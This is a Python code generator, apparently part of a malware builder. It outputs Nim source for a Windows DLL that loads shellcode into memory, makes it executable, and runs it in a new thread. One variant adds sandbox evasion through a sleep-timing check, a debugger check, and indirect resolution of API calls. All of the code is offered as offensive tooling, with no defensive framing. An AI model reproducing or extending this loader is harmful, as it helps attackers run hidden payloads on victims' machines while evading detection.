def inject_dll(func_name,iat ):
  if not iat:
    return"""
proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}=
  let processId = GetCurrentProcessId()
  echo "Current process ID: ", processId

  # Allouer mémoire
  var allocated: LPVOID = VirtualAlloc(nil, shellcode.len, MEM_COMMIT, PAGE_READWRITE)
  # Copier le shellcode obfusqué
  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)

  var oldProtect: DWORD

  discard VirtualProtect(allocated , cast[SIZE_T](shellcode.len), 
                          PAGE_EXECUTE_READ, addr oldProtect)

  var threadId: DWORD
  let thread = CreateThread(
    nil,
    0,
    cast[LPTHREAD_START_ROUTINE](allocated),
    nil,
    0,
    addr threadId
  )

  if thread == 0:
    echo "Thread creation failed"
    discard VirtualFree(allocated, 0, MEM_RELEASE)
    return

  echo "Thread created with ID: ", threadId
  discard WaitForSingleObject(thread, INFINITE)
  discard CloseHandle(thread)

  # Nettoyer
  discard VirtualFree(allocated, 0, MEM_RELEASE)


  proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()

  return true
  """
  elif iat:
    return """proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}=
  let time_to_wait = 2.0
  let start = epochTime()
  sleep(int(time_to_wait * 1000))
  let now = epochTime()
  if now - start < time_to_wait:
    quit(0)
  discard check_debbuging()

  let kernel32 = LoadLibraryA("kernel32.dll")
  let allocated = iat_VirtualAlloc(kernel32,shellcode.len)

  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)
  var oldProtect: DWORD

  let iat_protect = iat_VirtualProtect(kernel32,allocated,shellcode.len,PAGE_EXECUTE_READ, addr old_protect)

  if iat_protect == 0 :
    quit(0)

  var threadId: DWORD
  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))

  if thread == 0:
    echo "thread creation failed"
  discard WaitForSingleObject(thread,INFINITE)
  discard CloseHandle(thread)
  
proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""
